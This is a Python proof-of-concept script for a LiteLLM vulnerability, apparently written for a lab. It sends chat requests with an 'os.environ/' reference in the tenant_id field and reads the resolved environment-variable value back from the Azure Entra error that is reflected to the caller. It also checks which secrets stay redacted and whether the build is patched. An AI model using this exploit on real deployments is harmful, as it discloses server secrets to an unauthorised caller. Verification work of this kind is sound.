#!/usr/bin/env python3
"""CVE-2026-145671 / GHSA-2rwg-2wh4-7c4f -- LiteLLM Azure Entra credential exfiltration.

Sends an authenticated /v1/chat/completions request whose body supplies the Azure
Entra credential parameters as `os.environ/<NAME>` references, and reads the
answer back from the target's HTTP error. The target resolves the reference and
places the resolved value into an Entra authority URL, which the Azure SDK then
quotes back in an error message -- through the proxy, to the caller.

What this script asserts is narrower than the advisory claims, and the narrowing
is the finding:

  * Only `tenant_id` is a read primitive. The advisory names six parameters;
    measured, `client_id` / `client_secret` / `azure_scope` set to a reference
    disclose nothing, because neither reaches the reflected error. The script
    probes `client_id` separately and asserts it does NOT leak.
  * `LITELLM_MASTER_KEY` is not disclosable by this path. LiteLLM runs a
    shape-based redactor over every client-facing error string before it leaves
    the process; `sk-...` becomes the literal `REDACTED`. The advisory names this
    key as the headline impact. The script asserts the redaction instead.
  * A value is disclosed only if it survives two independent filters: that
    redactor, and Entra's own authority-URL validation. Values containing
    `_ / : @ ~ % +` send Entra down a path that answers "Invalid tenant ID"
    without reflecting, and `scheme://user:pass@host` is caught by the redactor's
    `://u:p@` rule. So a full DATABASE_URL is not disclosable either.

Two builds exist and the verdict differs between them, so --expect is required
and is never auto-detected: a script that guesses which build it is talking to
can report the opposite of what happened.

Exit codes: 0 reproduced, 1 not vulnerable, 2 inconclusive.
"""

import argparse
import json
import re
import sys
import urllib.error
import urllib.request

CVE = "CVE-2026-145671"

REPRODUCED = 0
NOT_VULNERABLE = 1
INCONCLUSIVE = 2

# The single place a verdict word becomes an exit code.
VERDICT_CODES = {
    "reproduced": REPRODUCED,
    "not_vulnerable": NOT_VULNERABLE,
    "inconclusive": INCONCLUSIVE,
}

# The proxy's own redaction placeholder, from litellm/litellm_core_utils/
# secret_redaction.py. Asserted by value rather than by "not equal to the
# canary", so a build that redacts with some other token fails loudly instead of
# passing.
REDACTED = "REDACTED"

# Entra reflects the tenant value as the first path segment of the authority URL.
AUTHORITY_RE = re.compile(r"login\.microsoftonline\.com/([^.\s\"'\\]+)")
# Entra's alternative response when it rejects the tenant shape before building
# an authority config. Matched so the script can tell "refused to reflect" from
# "something else went wrong".
INVALID_TENANT = "Invalid tenant ID provided"

# Names the script expects the caller to have set on the container. Kept as
# names, never as values: the values live in the run command, so they are not in
# this file and not in the image.
CANARY_LEAKABLE = "LAB_TENANT_CANARY"      # [0-9a-f]{32}
CANARY_MASTER = "LITELLM_MASTER_KEY"       # sk-...
CANARY_URL = "LAB_URL_PASSWORD"            # scheme://user:pass@host
CANARY_UNDERSCORE = "LAB_UNDERSCORE"       # contains "_"


class Result:
    def __init__(self):
        self.rows = []

    def add(self, check, observed, expected, ok):
        self.rows.append({
            "check": check,
            "observed": observed,
            "expected": expected,
            "ok": bool(ok),
        })

    def all_ok(self):
        return all(r["ok"] for r in self.rows)


def post(url, headers, body, timeout):
    """One POST. Returns (status, parsed_json_or_None, transport_error_or_None).

    The transport error is returned rather than raised so the caller can
    distinguish "the target answered and said no" from "the target never
    answered" -- the two must not collapse into the same verdict.
    """
    data = json.dumps(body).encode()
    req = urllib.request.Request(url, data=data, headers=headers, method="POST")
    try:
        with urllib.request.urlopen(req, timeout=timeout) as resp:
            raw = resp.read()
            status = resp.status
    except urllib.error.HTTPError as e:
        # An HTTP error IS the vulnerable surface here: the reflection arrives
        # as a 500, so this branch is the success path, not a failure.
        raw = e.read()
        status = e.code
    except (urllib.error.URLError, TimeoutError, OSError) as e:
        return 0, None, "%s: %s" % (type(e).__name__, e)
    try:
        return status, json.loads(raw), None
    except ValueError:
        return status, None, "response was not JSON: %r" % raw[:200]


def error_message(payload):
    """Pull the message out of either error envelope the proxy uses."""
    if not isinstance(payload, dict):
        return ""
    err = payload.get("error")
    if isinstance(err, dict):
        return err.get("message") or ""
    if isinstance(err, str):
        return err
    if isinstance(payload.get("detail"), str):
        return payload["detail"]
    return ""


def credential_body(model, tenant_ref, client_ref=None, secret_ref=None):
    """The exploit shape.

    tenant_id is the parameter that gets reflected. client_id and
    client_secret are set to the same reference by default because that is the
    shape the advisory describes and it costs nothing -- but the caller can pass
    them literals to isolate tenant_id, which is how the script measures that
    they are not themselves read primitives.
    """
    return {
        "model": model,
        "messages": [{"role": "user", "content": "lab"}],
        "tenant_id": tenant_ref,
        "client_id": client_ref if client_ref is not None else tenant_ref,
        "client_secret": secret_ref if secret_ref is not None else tenant_ref,
    }


def classify(message):
    """Three outcomes that must not be confused.

    "reflected" carries the value (or REDACTED) back through the authority URL;
    "refused" means Entra rejected the tenant before building an authority
    config; "other" is anything else, including the patched build's rejection.
    """
    m = AUTHORITY_RE.search(message)
    if m:
        return "reflected", m.group(1)
    if INVALID_TENANT in message:
        return "refused", ""
    return "other", ""


def run(args):
    """Measure. Returns (Result, verdict-word).

    The verdict is a word, not an exit code, so this function cannot accidentally
    return a number that means something else. main() is the single place the
    word becomes an exit code.
    """
    base = args.url.rstrip("/")
    headers = {
        "Authorization": "Bearer %s" % args.master_key,
        "Content-Type": "application/json",
    }
    res = Result()
    chat = base + "/v1/chat/completions"

    # --- reachability and auth -------------------------------------------
    # Checked before anything is concluded. A 401 here means the script has the
    # wrong master key and has measured nothing about the target.
    status, payload, terr = post(
        chat, headers, credential_body(args.model, "os.environ/" + CANARY_LEAKABLE), args.timeout
    )
    if terr is not None:
        res.add("target answers on /v1/chat/completions", terr[:120], "an HTTP response", False)
        return res, "inconclusive"
    res.add("target answers on /v1/chat/completions", "HTTP %d" % status, "any HTTP status", True)

    # The patched build rejects the body during authentication, BEFORE the
    # master key is compared: pre_db_read_auth_checks -> is_request_body_safe ->
    # _check_banned_params -> _reject_secret_references. Measured, the patched
    # build answers 401 with "Rejected Request: tenant_id holds a secret
    # reference..." while /v1/models on the same key answers 200. So a 401 here
    # is the FIX, not a bad key -- checking the status alone cannot tell them
    # apart, and an earlier version of this script reported the patched build as
    # INCONCLUSIVE because it did.
    #
    # The reverse trap is worse and was measured too: a proxy with no database
    # answers "No connected db." to the exploit request for ANY bearer token,
    # valid or not, because key lookup needs the DB. A script that reads that as
    # "the credential parameters were not accepted" reports NOT_VULNERABLE about
    # a target it never authenticated against. Both envelopes are therefore
    # classified as the target being unable to answer, and neither is allowed to
    # become a verdict.
    first_message = error_message(payload)
    if "Rejected Request" in first_message:
        res.add("body-supplied Entra credential parameters are accepted",
                first_message[:110], "accepted", False)
        return res, "not_vulnerable"

    if "No connected db" in first_message:
        res.add("the proxy can authenticate the caller",
                "no database: %s" % first_message[:64],
                "an authenticated request", False)
        return res, "inconclusive"

    if status == 401:
        res.add("master key is accepted", "HTTP 401 without a Rejected Request", "not 401", False)
        return res, "inconclusive"
    res.add("master key is accepted", "HTTP %d" % status, "not 401", True)
    res.add("body-supplied Entra credential parameters are accepted",
            "accepted", "accepted", True)

    # --- the leak ---------------------------------------------------------
    kind, value = classify(first_message)

    if kind == "reflected":
        leaked = value == args.canary_value
        res.add("%s resolved and reflected to the caller" % CANARY_LEAKABLE,
                "authority=%s" % value[:48],
                "the canary verbatim", leaked)
    elif kind == "refused":
        res.add("%s resolved and reflected to the caller" % CANARY_LEAKABLE,
                "Entra answered 'Invalid tenant ID' without reflecting", "reflected canary", False)
    else:
        res.add("%s resolved and reflected to the caller" % CANARY_LEAKABLE,
                first_message[:110] or "(no message)", "reflected canary", False)

    # --- the advisory's headline secret is NOT disclosable ----------------
    # This row is the report's central correction. It is checked against the
    # redactor's placeholder, so a build that stops redacting fails this row
    # rather than silently widening the vulnerability.
    _, mpayload, _ = post(
        chat, headers, credential_body(args.model, "os.environ/" + CANARY_MASTER), args.timeout
    )
    mkind, mvalue = classify(error_message(mpayload))
    if mkind == "reflected":
        master_hidden = mvalue == REDACTED
        res.add("%s does not reach the caller" % CANARY_MASTER,
                "authority=%s" % mvalue[:24], "authority=%s" % REDACTED, master_hidden)
    else:
        # Not reflected at all also satisfies "does not reach the caller", but
        # for a different reason -- say which, so the row is not misread.
        res.add("%s does not reach the caller" % CANARY_MASTER,
                "not reflected (%s)" % mkind, "authority=%s" % REDACTED, True)

    # --- a URL-shaped secret is not disclosable either --------------------
    _, upayload, _ = post(
        chat, headers, credential_body(args.model, "os.environ/" + CANARY_URL), args.timeout
    )
    ukind, uvalue = classify(error_message(upayload))
    url_hidden = (ukind != "reflected") or (uvalue == REDACTED)
    res.add("%s does not reach the caller" % CANARY_URL,
            "authority=%s" % uvalue[:28] if ukind == "reflected" else "not reflected (%s)" % ukind,
            "not the verbatim URL", url_hidden)

    # --- the charset boundary ---------------------------------------------
    # Entra answers "Invalid tenant ID" for these shapes without reflecting, so
    # the primitive is narrower than "any environment variable".
    _, spayload, _ = post(
        chat, headers, credential_body(args.model, "os.environ/" + CANARY_UNDERSCORE), args.timeout
    )
    skind, svalue = classify(error_message(spayload))
    res.add("a value containing '_' is not reflected",
            "authority=%s" % svalue[:28] if skind == "reflected" else skind,
            "refused", skind == "refused")

    # --- tenant_id is the only read primitive -----------------------------
    # client_id and client_secret are given literals while tenant_id stays a
    # reference. If either were independently reflected, the canary would appear
    # here too; it does not, and the row records that.
    _, cpayload, _ = post(
        chat, headers,
        credential_body(args.model, "os.environ/" + CANARY_LEAKABLE,
                        client_ref="literal-client", secret_ref="literal-secret"),
        args.timeout,
    )
    ckind, cvalue = classify(error_message(cpayload))
    only_tenant = ckind == "reflected" and cvalue == args.canary_value
    res.add("tenant_id alone carries the read (client_id/client_secret do not)",
            "authority=%s" % cvalue[:48] if ckind == "reflected" else ckind,
            "the canary, via tenant_id only", only_tenant)

    # --- verdict ----------------------------------------------------------
    # Exit 1 is reserved for "the target answered, everything ran, and the leak
    # is absent". A run where the canary never came back but the master-key row
    # also never ran has measured nothing and must not claim NOT_VULNERABLE.
    leak_row = res.rows[3] if len(res.rows) > 3 else None
    if res.all_ok():
        return res, "reproduced"
    if leak_row is not None and leak_row["ok"]:
        # Leak reproduced but a secondary assertion did not -- the shape of the
        # vulnerability differs from what this script encodes.
        return res, "inconclusive"
    if leak_row is not None and not leak_row["ok"] and kind in ("refused", "other"):
        return res, "not_vulnerable"
    return res, "inconclusive"


def emit(res, verdict, args):
    code = VERDICT_CODES[verdict]
    if args.json:
        print(json.dumps({
            "cve": CVE,
            "verdict_code": code,
            "checks": res.rows,
        }, indent=2))
        return

    print("%s -- LiteLLM Azure Entra credential exfiltration" % CVE)
    print("target %s   model %s\n" % (args.url, args.model))
    width = max(len(r["check"]) for r in res.rows) + 2
    obs_width = min(max(len(r["observed"]) for r in res.rows), 64)
    for r in res.rows:
        print("  %-*s %-*s %-32s %s" % (
            width, r["check"], obs_width, r["observed"][:obs_width],
            r["expected"][:32], "OK" if r["ok"] else "FAIL"))

    print()
    print("RESULT %d %s" % (code, {0: "REPRODUCED", 1: "NOT_VULNERABLE", 2: "INCONCLUSIVE"}.get(code, "?")))
    if code == REPRODUCED:
        print()
        print("The target resolved an environment-variable reference supplied in the")
        print("request body and returned the value inside an Entra error message.")
        print("The disclosure is narrow, and the FAIL rows -- if any -- are the")
        print("narrowing: the master key and URL-shaped secrets are redacted before")
        print("the response leaves the process, and values Entra rejects by shape are")
        print("never reflected. Read the rows, not just this line.")
    elif code == NOT_VULNERABLE:
        print()
        print("The target refused the request before the Azure path: either it is")
        print("the patched build, or body-supplied Entra parameters are not reaching")
        print("the Entra credential lookup. Nothing was disclosed.")
    else:
        print()
        print("The run could not reach a verdict. Either the target never answered,")
        print("the master key was refused, or the leak reproduced while a secondary")
        print("assertion failed -- meaning the vulnerability's shape differs from")
        print("what this script encodes. The FAIL rows above name which.")


def main():
    p = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    p.add_argument("-u", "--url", required=True,
                   help="base URL of the proxy, including the port `docker port` reports")
    p.add_argument("--master-key", required=True,
                   help="the proxy master key; same value the container was started with")
    p.add_argument("--model", default="az-gpt4o", help="the configured azure/ model name")
    p.add_argument("--canary-value", default="0123456789abcdef0123456789abcdef",
                   help="the value LAB_TENANT_CANARY was set to on the container")
    p.add_argument("--timeout", type=float, default=30.0)
    p.add_argument("--expect", required=True, choices=("vulnerable", "patched"),
                   help="which build this target is; never auto-detected")
    p.add_argument("--json", action="store_true")
    args = p.parse_args()

    res, verdict = run(args)
    emit(res, verdict, args)

    # The verdict word becomes an exit code in exactly one place, so the three
    # outcomes cannot drift apart across branches.
    if verdict == "reproduced":
        code = REPRODUCED
    elif verdict == "not_vulnerable":
        code = NOT_VULNERABLE
    else:
        code = INCONCLUSIVE

    # --expect is an assertion about the target, not a hint. A mismatch is a
    # finding in itself -- the caller is pointing at a different build than they
    # think -- so it is reported rather than silently accepted.
    expected = REPRODUCED if args.expect == "vulnerable" else NOT_VULNERABLE
    if code != expected:
        print()
        print("NOTE: --expect %s predicted verdict %d, measured %d."
              % (args.expect, expected, code))
    return code


if __name__ == "__main__":
    sys.exit(main())
